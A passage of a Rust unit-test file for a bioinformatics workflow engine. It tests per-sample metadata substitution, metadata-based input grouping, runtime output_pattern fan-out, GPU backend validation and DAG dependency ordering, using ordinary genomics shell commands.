    assert_eq!(s2.shell.as_deref(), Some("cutadapt -a CTGTCTCTTA "));

    // Column that no row defines renders empty on every instance.
    for name in ["qc_control_S1", "qc_control_S2"] {
        let rule = config.rules.iter().find(|r| r.name == name).expect(name);
        assert_eq!(rule.shell.as_deref(), Some("check "));
    }
}

#[test]
fn meta_namespace_resolves_input_paths_and_dag_edges() {
    // A rule-level `input` entry can be `{meta.<column>}` — the path is a
    // plan-time literal after expansion, so exact-match DAG edge inference
    // connects it to the producer.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbam_path\nS1\taligned/S1.bam\nS2\taligned/S2.bam\n",
        r#"
        [[sample_groups]]
        name = "control"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "map"
        output = ["aligned/{sample}.bam"]
        shell = "echo hi > {output[0]}"

        [[rules]]
        name = "call"
        input = ["{meta.bam_path}"]
        output = ["calls/{sample}.vcf"]
        shell = "bcftools call {input[0]} -o {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    let call_s1 = config
        .rules
        .iter()
        .find(|r| r.name == "call_control_S1")
        .expect("call S1 instance");
    assert_eq!(call_s1.input.to_vec(), vec!["aligned/S1.bam"]);
    let call_s2 = config
        .rules
        .iter()
        .find(|r| r.name == "call_control_S2")
        .expect("call S2 instance");
    assert_eq!(call_s2.input.to_vec(), vec!["aligned/S2.bam"]);

    let dag = crate::dag::WorkflowDag::from_rules(&config.rules).unwrap();
    assert_eq!(
        dag.dependencies("call_control_S1").unwrap(),
        vec!["map_control_S1"]
    );
    assert_eq!(
        dag.dependencies("call_control_S2").unwrap(),
        vec!["map_control_S2"]
    );
}

#[test]
fn meta_namespace_in_when_renders_per_instance() {
    // methylseq-style endedness gate: the per-sample column is substituted
    // into `when` so `'SE' == 'SE'`-style predicates evaluate per instance;
    // a sample with no metadata row renders empty (gate closed).
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tendedness\nSE1\tSE\nPE1\tPE\n",
        r#"
        [[sample_groups]]
        name = "control"
        samples = ["SE1", "PE1", "X1"]
        "#,
        r#"
        [[rules]]
        name = "trim"
        input = ["raw/{sample}_R1.fastq.gz"]
        output = ["trimmed/{sample}.fq"]
        when = "config.single_end_mode || {meta.endedness} == 'SE'"
        shell = "cp {input[0]} {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    let se1 = config
        .rules
        .iter()
        .find(|r| r.name == "trim_control_SE1")
        .expect("SE1 instance");
    assert_eq!(
        se1.when.as_deref(),
        Some("config.single_end_mode || 'SE' == 'SE'")
    );
    // PE1 and X1 are pruned at PLAN time (the baked gate evaluates false),
    // so the plan-time instance set matches the runtime verdict — no
    // phantom instances in dry-run/validate output.
    assert!(
        config
            .rules
            .iter()
            .all(|r| r.name != "trim_control_PE1" && r.name != "trim_control_X1"),
        "gated instances must not survive planning"
    );
}

#[test]
fn meta_namespace_lookup_falls_back_to_pair_id() {
    // Pair workflows: metadata rows keyed by pair_id (or experiment) still
    // resolve — the instance's sample-like bindings are tried in order.
    let (_dir, workflow_path) = metadata_workflow(
        "pair_id\tstudy\nP1\tcase\nP2\tcontrol\n",
        "",
        r#"
        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"
        control = "N2"

        [[rules]]
        name = "cmp"
        input = ["reads/{pair_id}/in.txt"]
        output = ["cmp/{pair_id}.txt"]
        shell = "echo {meta.study} {pair_id}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    let p1 = config
        .rules
        .iter()
        .find(|r| r.name == "cmp_P1")
        .expect("P1 instance");
    assert_eq!(p1.shell.as_deref(), Some("echo case P1"));
    let p2 = config
        .rules
        .iter()
        .find(|r| r.name == "cmp_P2")
        .expect("P2 instance");
    assert_eq!(p2.shell.as_deref(), Some("echo control P2"));
}

#[test]
fn input_groups_group_by_meta_fans_out_one_instance_per_value() {
    // chipseq multi-antibody (issue #227 item 4): group files by a metadata
    // column value instead of a pattern wildcard. 3 samples × 2 antibody
    // values → 2 instances; `{input}` is the group's files space-joined
    // (sorted), `{input_group.sample}` the sample names, and the group key
    // binds under the COLUMN name (`{antibody}`). Rows with an empty column
    // value are skipped.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("results/mapping")).unwrap();
    for sample in ["S1", "S2", "S3", "S4"] {
        std::fs::write(
            dir.path().join(format!("results/mapping/{sample}.bam")),
            "bam",
        )
        .unwrap();
    }
    let (_dir, workflow_path) = {
        std::fs::write(
            dir.path().join("samples.tsv"),
            "sample\tantibody\nS1\tH3K27ac\nS2\tH3K27ac\nS3\tInput\nS4\t\n",
        )
        .unwrap();
        let workflow_path = dir.path().join("chipseq.oxoflow");
        std::fs::write(
            &workflow_path,
            r#"
            [workflow]
            name = "chipseq"
            metadata_file = "samples.tsv"

            [[rules]]
            name = "peaks"
            input_groups = [
                { pattern = "results/mapping/{sample}.bam", group_by = "meta.antibody" }
            ]
            output = ["peaks/{antibody}.bed"]
            shell = "macs2 callpeak -t {input} -n {antibody} --outdir peaks && echo {input_group.sample}"
            "#,
        )
        .unwrap();
        (dir, workflow_path)
    };
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    let h3 = config
        .rules
        .iter()
        .find(|r| r.name == "peaks_H3K27ac")
        .expect("H3K27ac instance");
    assert_eq!(
        h3.input.to_vec(),
        vec![
            "results/mapping/S1.bam".to_string(),
            "results/mapping/S2.bam".to_string(),
        ]
    );
    // `{input}` stays literal at expansion (execution-time rendering); the
    // group key binds under the COLUMN name (`{antibody}`) and
    // `{input_group.sample}` is the group's space-joined sample names.
    assert_eq!(
        h3.shell.as_deref(),
        Some("macs2 callpeak -t {input} -n H3K27ac --outdir peaks && echo S1 S2")
    );
    let input = config
        .rules
        .iter()
        .find(|r| r.name == "peaks_Input")
        .expect("Input instance");
    assert_eq!(input.input.to_vec(), vec!["results/mapping/S3.bam"]);
    assert_eq!(
        input.shell.as_deref(),
        Some("macs2 callpeak -t {input} -n Input --outdir peaks && echo S3")
    );
    // The empty-antibody row (S4) and its bam are skipped entirely.
    assert!(!config.rules.iter().any(|r| r.name == "peaks_S4"));
    assert!(!config.rules.iter().any(|r| {
        r.input
            .to_vec()
            .contains(&"results/mapping/S4.bam".to_string())
    }));
}

#[test]
fn input_groups_group_by_meta_rejects_sample_in_outputs() {
    // Metadata-grouped instances have no single {sample} binding — the
    // group key (column name) is the only binding. Outputs referencing a
    // pattern wildcard are a plan-time validation error.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("results/mapping")).unwrap();
    std::fs::write(dir.path().join("results/mapping/S1.bam"), "bam").unwrap();
    std::fs::write(
        dir.path().join("samples.tsv"),
        "sample\tantibody\nS1\tH3K27ac\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("chipseq.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "chipseq"
        metadata_file = "samples.tsv"

        [[rules]]
        name = "peaks"
        input_groups = [
            { pattern = "results/mapping/{sample}.bam", group_by = "meta.antibody" }
        ]
        output = ["peaks/{sample}.bed"]
        shell = "echo {input} > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("{sample}"),
        "error should name the forbidden wildcard: {err}"
    );
}

#[test]
fn input_groups_group_by_meta_rejects_keep() {
    // `keep` selects pattern wildcards to bind into the instance map —
    // meaningless when the group key comes from metadata, where the spec
    // says the instance map binds only the column name.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("results/mapping")).unwrap();
    std::fs::write(dir.path().join("results/mapping/S1.bam"), "bam").unwrap();
    std::fs::write(
        dir.path().join("samples.tsv"),
        "sample\tantibody\nS1\tH3K27ac\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("chipseq.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "chipseq"
        metadata_file = "samples.tsv"

        [[rules]]
        name = "peaks"
        input_groups = [
            { pattern = "results/mapping/{sample}.bam", group_by = "meta.antibody", keep = "sample" }
        ]
        output = ["peaks/{antibody}.bed"]
        shell = "echo {input} > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("keep"),
        "error should mention keep: {err}"
    );
}

#[test]
fn input_groups_group_by_meta_unknown_column_errors() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("results/mapping")).unwrap();
    std::fs::write(dir.path().join("results/mapping/S1.bam"), "bam").unwrap();
    std::fs::write(
        dir.path().join("samples.tsv"),
        "sample\tantibody\nS1\tH3K27ac\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("chipseq.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "chipseq"
        metadata_file = "samples.tsv"

        [[rules]]
        name = "peaks"
        input_groups = [
            { pattern = "results/mapping/{sample}.bam", group_by = "meta.notacolumn" }
        ]
        output = ["peaks/{antibody}.bed"]
        shell = "echo {input} > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("notacolumn"),
        "error should name the unknown column: {err}"
    );
}

// ---------------------------------------------------------------------------
// output_pattern (runtime-discovered fan-out, issue #227 item 5)
// ---------------------------------------------------------------------------

#[test]
fn output_pattern_config_parses() {
    // `output_pattern` declares files whose enumeration happens at RUNTIME
    // (filesystem scan after the producer instance completes). A fresh
    // wildcard `{part}` combines with an existing `{sample}` wildcard.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("parts.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "parts"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{sample}_{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/S1_a.txt"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{sample}_{part}.txt"]
        output = ["results/merged/{sample}_{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let split = config
        .rules
        .iter()
        .find(|r| r.name == "split")
        .expect("split rule");
    assert_eq!(
        split.output_pattern.as_deref(),
        Some("results/chunks/{sample}_{part}.txt")
    );
    // The consumer references the fresh wildcard: not instantiated at plan
    // time (empty domain), but tracked as a pending consumer.
    assert!(
        config.rules.iter().all(|r| r.name != "collect"),
        "consumer of a fresh wildcard must not be instantiated at plan time"
    );
    assert_eq!(
        config.pending_output_pattern_consumers_of("split"),
        vec!["collect".to_string()]
    );
    // The producer records itself under the fresh wildcard name.
    assert_eq!(
        config.output_pattern_producer_of("collect").as_deref(),
        Some("split")
    );
}

#[test]
fn output_pattern_and_output_mutually_exclusive_errors() {
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("both.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "both"

        [[rules]]
        name = "split"
        output = ["results/chunks/a.txt"]
        output_pattern = "results/chunks/{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/a.txt"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("output_pattern")
            && err.to_string().contains("output")
            && err.to_string().contains("mutually exclusive"),
        "error should call out the mutual exclusion: {err}"
    );
}

#[test]
fn gpus_without_container_backend_errors() {
    // `gpus` only applies to container backends (docker `--gpus`); on a
    // system/conda rule the flag would be silently ignored, so it is a
    // validation error instead.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("gpus.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "gpus"

        [[rules]]
        name = "smi"
        output = ["out/smi.txt"]
        environment = { gpus = "all" }
        shell = "nvidia-smi > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("gpus") && err.to_string().contains("docker"),
        "error should point at the backend mismatch: {err}"
    );
}

#[test]
fn gpus_with_singularity_errors_not_implemented() {
    // GPU passthrough currently maps only to docker's --gpus; singularity
    // --nv is not implemented, and passing validation silently would be
    // the exact "silently ignored flag" pattern validation exists to kill.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("gpus-sif.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "gpus-sif"

        [[rules]]
        name = "smi"
        output = ["out/smi.txt"]
        environment = { singularity = "docker://biocontainers/bwa:0.7.17", gpus = "all" }
        shell = "nvidia-smi > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("gpus") && err.to_string().contains("docker"),
        "error should point at the docker-only contract: {err}"
    );
}

#[test]
fn gpus_with_docker_passes_expansion() {
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("gpus-ok.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "gpus-ok"

        [[rules]]
        name = "smi"
        output = ["out/smi.txt"]
        environment = { docker = "nvidia/cuda:12.6.3-base-ubuntu24.04", gpus = "all" }
        shell = "nvidia-smi > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules[0].environment.gpus.as_deref(), Some("all"));
}

#[test]
fn output_pattern_rejects_transform_rules() {
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("transform.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "transform"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        transform = { split = { by = "part", values = ["a", "b"] }, map = "echo {part} > chunk", combine = { shell = "cat" } }
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("transform"),
        "transform rules cannot declare output_pattern: {err}"
    );
}

#[test]
fn output_pattern_fresh_consumer_declared_before_producer_warns() {
    // Declaration order matters: the fan-out pass can only attach a
    // consumer to a producer that is known at plan time. A consumer that
    // references the fresh wildcard BEFORE the producer is declared gets a
    // warning, not an error — the producer may still be found later.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("order.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "order"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{sample}_{part}.txt"]
        output = ["results/merged/{sample}_{part}.txt"]
        shell = "cat {input} > {output}"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{sample}_{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/S1_a.txt"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    // Warning, not error: expand succeeds and the consumer is still
    // attached to the producer once the producer's declaration appears.
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.output_pattern_producer_of("collect").as_deref(),
        Some("split")
    );
    assert_eq!(
        config.pending_output_pattern_consumers_of("split"),
        vec!["collect".to_string()]
    );
}

#[test]
fn output_pattern_duplicate_fresh_wildcard_errors() {
    // One producer per fresh wildcard in v1: two rules declaring the same
    // `{interval}` vocabulary would both claim the consumer.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("dup.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "dup"

        [[rules]]
        name = "producer_a"
        output_pattern = "results/a/{interval}.txt"
        shell = "mkdir -p results/a && echo a > results/a/i1.txt"

        [[rules]]
        name = "producer_b"
        output_pattern = "results/b/{interval}.txt"
        shell = "mkdir -p results/b && echo b > results/b/i1.txt"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("interval"),
        "error should name the duplicate fresh wildcard: {err}"
    );
}

#[test]
fn output_pattern_without_wildcards_errors() {
    // A pattern that cannot enumerate anything is a configuration error.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("nowild.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "nowild"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/all.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/all.txt"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("wildcard"),
        "error should explain the missing wildcard: {err}"
    );
}

#[test]
fn output_pattern_fanout_instantiates_consumers_from_discovered_domain() {
    // The runtime fan-out: after the producer instance completes, its
    // files are discovered from disk, contributed to the producer's
    // domain, and the deferred consumer is instantiated once per
    // discovered value with the bindings baked in.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("fanout.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "fanout"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/1.txt"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{part}.txt"]
        output = ["results/merged/{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert!(config.get_rule("split").is_some());
    assert!(
        config.get_rule("collect").is_none(),
        "consumer deferred at plan time"
    );

    // Simulate the producer completing: it wrote 3 files.
    for part in ["1", "2", "3"] {
        let path = dir.path().join(format!("results/chunks/{part}.txt"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, part).unwrap();
    }
    let split = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&split, dir.path())
        .unwrap();
    assert_eq!(combos.len(), 3);
    let added = config.contribute_output_pattern_domain("split", combos);
    assert_eq!(added, 3, "all three parts are new");

    let new_names = config.expand_output_pattern_consumers().unwrap();
    assert_eq!(new_names, vec!["collect_1", "collect_2", "collect_3"]);

    let c1 = config.get_rule("collect_1").expect("collect_1 instance");
    assert_eq!(c1.input.to_vec(), vec!["results/chunks/1.txt"]);
    assert_eq!(c1.output.to_vec(), vec!["results/merged/1.txt"]);
    // Executor placeholders stay for execution-time rendering; only the
    // wildcard bindings are baked.
    assert_eq!(c1.shell.as_deref(), Some("cat {input} > {output}"));
    assert_eq!(
        config.expansion_templates.get("collect_1"),
        Some(&"collect".to_string())
    );
    // The consumer left the pending set.
    assert!(
        config
            .pending_output_pattern_consumers_of("split")
            .is_empty()
    );
    // Idempotency: re-running the pass creates nothing new.
    assert!(config.expand_output_pattern_consumers().unwrap().is_empty());
}

#[test]
fn output_pattern_domain_unions_across_producer_samples() {
    // Per-instance union semantics: a producer that fans out over
    // {sample} contributes each sample's slice of the domain; the
    // consumer is instantiated on the UNION, with the sample binding
    // reconstructed from the producer instance that discovered the file.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("union.oxoflow");
    for file in [
        "results/chunks/S1_p1.txt",
        "results/chunks/S1_p2.txt",
        "results/chunks/S2_p1.txt",
    ] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "union"

        [[sample_groups]]
        name = "samples"
        samples = ["S1", "S2"]

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{sample}_{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/S1_p1.txt"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{sample}_{part}.txt"]
        output = ["results/merged/{sample}_{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // The producer fanned out over {sample} at plan time (group-branch
    // instance naming: name_group_sample), each instance carrying its
    // baked slice of the pattern.
    let s1 = config
        .get_rule("split_samples_S1")
        .expect("split_samples_S1 instance");
    assert_eq!(
        s1.output_pattern.as_deref(),
        Some("results/chunks/S1_{part}.txt")
    );
    assert!(config.get_rule("collect").is_none());

    // S1 completes first: contributes {p1, p2} (with the S1 binding).
    let combos_s1 = config
        .discover_output_pattern_files(s1, dir.path())
        .unwrap();
    assert_eq!(combos_s1.len(), 2);
    config.contribute_output_pattern_domain("split", combos_s1.clone());

    // S2 completes: contributes {p1} with the S2 binding.
    let s2 = config
        .get_rule("split_samples_S2")
        .cloned()
        .expect("split_samples_S2 instance");
    let combos_s2 = config
        .discover_output_pattern_files(&s2, dir.path())
        .unwrap();
    assert_eq!(combos_s2.len(), 1);
    assert_eq!(combos_s2[0].get("sample").map(String::as_str), Some("S2"));
    let added = config.contribute_output_pattern_domain("split", combos_s2);
    assert_eq!(added, 1);
    // Re-contributing the same combos is a no-op (union semantics).
    assert_eq!(
        config.contribute_output_pattern_domain("split", combos_s1.clone()),
        0
    );

    // Failure attribution must survive the template being replaced by its
    // instances: `get_rule("split")` is gone, but the pending consumers
    // are still resolvable from the producer TEMPLATE (rule_templates).
    assert!(config.get_rule("split").is_none());
    assert_eq!(
        config.pending_output_pattern_consumers_of("split"),
        vec!["collect"]
    );

    let new_names = config.expand_output_pattern_consumers().unwrap();
    assert_eq!(
        new_names,
        vec!["collect_S1_p1", "collect_S1_p2", "collect_S2_p1"]
    );
    let c = config.get_rule("collect_S2_p1").unwrap();
    assert_eq!(c.input.to_vec(), vec!["results/chunks/S2_p1.txt"]);
    assert_eq!(c.shell.as_deref(), Some("cat {input} > {output}"));

    // The pending set is drained by the fan-out: no consumers left to
    // attribute after successful instantiation.
    assert!(
        config
            .pending_output_pattern_consumers_of("split")
            .is_empty()
    );
}

#[test]
fn output_pattern_zero_discoveries_leaves_consumers_pending() {
    // A producer that completed but produced no matching files contributes
    // nothing; its consumers stay pending (instantiated only if another
    // producer instance contributes the domain).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("empty.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "empty"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        shell = "mkdir -p results/chunks"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{part}.txt"]
        output = ["results/merged/{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let split = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&split, dir.path())
        .unwrap();
    assert!(combos.is_empty());
    assert_eq!(config.contribute_output_pattern_domain("split", combos), 0);
    assert!(config.expand_output_pattern_consumers().unwrap().is_empty());
    // Still pending, awaiting a future contribution.
    assert_eq!(
        config.pending_output_pattern_consumers_of("split"),
        vec!["collect".to_string()]
    );
}

#[test]
fn output_pattern_consumer_chain_bakes_output_pattern() {
    // A rule that consumes one fresh wildcard and produces another
    // (chain, e.g. interval scatter → per-region calls): deferred as a
    // consumer, instantiated with its OWN output_pattern baked per
    // discovery combo, ready to produce the next generation.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("chain.oxoflow");
    for file in ["results/a/i1.txt", "results/a/i2.txt"] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "chain"

        [[rules]]
        name = "split"
        output_pattern = "results/a/{interval}.txt"
        shell = "mkdir -p results/a && echo x > results/a/i1.txt"

        [[rules]]
        name = "calls"
        input = ["results/a/{interval}.txt"]
        output_pattern = "results/b/{interval}_{region}.txt"
        shell = "mkdir -p results/b && cp {input} results/b/i1_r1.txt"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert!(
        config.get_rule("calls").is_none(),
        "chained rule deferred as a consumer"
    );

    let split = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&split, dir.path())
        .unwrap();
    assert_eq!(combos.len(), 2);
    config.contribute_output_pattern_domain("split", combos);

    let new_names = config.expand_output_pattern_consumers().unwrap();
    assert_eq!(new_names, vec!["calls_i1", "calls_i2"]);
    let c = config.get_rule("calls_i1").unwrap();
    assert_eq!(c.input.to_vec(), vec!["results/a/i1.txt"]);
    // The chained rule's own pattern carries the consumed binding baked
    // in; {region} stays fresh for the NEXT producer generation.
    assert_eq!(
        c.output_pattern.as_deref(),
        Some("results/b/i1_{region}.txt")
    );
    // Its instances are producers too.
    assert_eq!(
        config.output_pattern_template_of("calls_i1").as_deref(),
        Some("calls")
    );
}

#[test]
fn output_pattern_unrelated_wildcard_is_not_a_fresh_reference() {
    // `{nope}` is not the producer's vocabulary: the consumer must not be
    // deferred as an output_pattern consumer (the engine's permissive
    // stance — unknown wildcards stay literal for later expansion; the
    // execution-time residual guard covers engine-known names).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("unknown.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "unknown"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/a.txt"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{nope}.txt"]
        output = ["results/merged/{nope}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    // Not deferred: the rule stays in the plan as a regular rule.
    assert!(config.get_rule("collect").is_some());
    assert!(config.output_pattern_producer_of("collect").is_none());
    assert!(
        config
            .pending_output_pattern_consumers_of("split")
            .is_empty()
    );
}

// ── Issue #296: [[values]] fan-out trigger must scan output_pattern ────────

#[test]
fn output_pattern_values_only_reference_fans_out_per_value() {
    // A producer referencing a [[values]] table ONLY in its output_pattern
    // must fan out per value — the pattern is a production-domain
    // declaration exactly as it already is for pair/group triggers. Before
    // the fix the rule stayed a single instance with the literal
    // `{assembler}` token baked into its pattern, while per-value
    // consumers (which DO fan out via expand_inputs) lost their producer.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296"

        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[rules]]
        name = "assemble"
        output_pattern = "results/{assembler}/part.txt"
        shell = "scripts/build_all.sh"

        [[rules]]
        name = "summarize"
        expand_inputs = [{ pattern = "results/{assembler}/part.txt" }]
        output = ["results/summary_{assembler}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // The producer fans out per value, pattern baked per instance.
    let spades = config
        .get_rule("assemble_assembler_spades")
        .expect("spades producer instance");
    assert_eq!(
        spades.output_pattern.as_deref(),
        Some("results/spades/part.txt")
    );
    assert_eq!(
        config
            .expansion_values
            .get("assemble_assembler_spades")
            .and_then(|v| v.get("assembler").map(String::as_str)),
        Some("spades")
    );
    let megahit = config
        .get_rule("assemble_assembler_megahit")
        .expect("megahit producer instance");
    assert_eq!(
        megahit.output_pattern.as_deref(),
        Some("results/megahit/part.txt")
    );

    // The values-bound pattern wildcard is NOT fresh: no producer
    // registration and no consumer deferral — plan-time values fan-out is
    // the domain.
    assert!(config.output_pattern_producers.is_empty());
    assert!(config.pending_output_pattern.is_empty());

    // End-to-end ordering (the second half of the bug): before the DAG
    // registered output_pattern producer-side, the per-value consumers had
    // NO edge to their producer and the execution order ran them FIRST.
    // The expansion pass materializes each consumer's expand_inputs pattern
    // to its own concrete path, so the edge is exact and per-value.
    let dag = crate::WorkflowDag::from_rules(&config.rules).unwrap();
    assert_eq!(
        dag.dependencies("summarize_assembler_spades").unwrap(),
        vec!["assemble_assembler_spades"]
    );
    assert_eq!(
        dag.dependencies("summarize_assembler_megahit").unwrap(),
        vec!["assemble_assembler_megahit"]
    );
    let order = dag.execution_order().unwrap();
    let spades_pos = |name: &str| order.iter().position(|n| n == name).unwrap();
    assert!(
        spades_pos("assemble_assembler_spades") < spades_pos("summarize_assembler_spades"),
        "producer must order before its consumer: {order:?}"
    );
}

#[test]
fn output_pattern_values_and_pair_dimensions_compose_through_pattern() {
    // Orthogonal fan-out through the pattern: a producer whose
    // output_pattern carries BOTH a values wildcard and a pair wildcard
    // fans out over the Cartesian product, with every bound wildcard
    // baked per instance (mirrors the pair-branch pattern baking).
    let dir = tempfile::tempdir().unwrap();
